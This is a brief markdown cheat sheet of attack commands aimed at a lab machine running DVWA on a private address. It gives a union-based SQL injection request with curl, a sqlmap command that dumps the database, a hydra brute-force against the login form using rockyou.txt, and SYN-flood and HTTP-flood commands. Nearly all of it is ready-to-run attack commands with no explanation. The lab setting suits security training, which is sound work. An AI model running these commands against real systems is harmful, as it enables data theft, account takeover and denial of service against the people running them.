# Attack Simulation Commands (Machine 1 -> Machine 2)

### 1. SQL Injection (DVWA)
```bash
# Single union-based query
curl -G "[http://192.168.100.41/DVWA/vulnerabilities/sqli/](http://192.168.100.41/DVWA/vulnerabilities/sqli/)" \
  --data-urlencode "id=1' UNION SELECT user,password FROM users-- -" \
  --data-urlencode "Submit=Submit" \
  -H "Cookie: PHPSESSID=<YOUR_SESSION_ID>; security=low"

# Automated database dump via sqlmap
sqlmap -u "[http://192.168.100.41/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit#](http://192.168.100.41/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit#)" \
  --cookie="PHPSESSID=<YOUR_SESSION_ID>; security=low" \
  --batch --dump
###2. Brute Force (DVWA Login)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.100.41 http-get-form \
  "/DVWA/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: PHPSESSID=<YOUR_SESSION_ID>; security=low:F=Username and/or password incorrect."
###3. DDoS Simulation
# SYN Flood (Network Layer)
sudo hping3 -S --flood -V -p 80 192.168.100.41

# HTTP Application-Layer Flood
ab -n 100000 -c 500 [http://192.168.100.41/](http://192.168.100.41/)
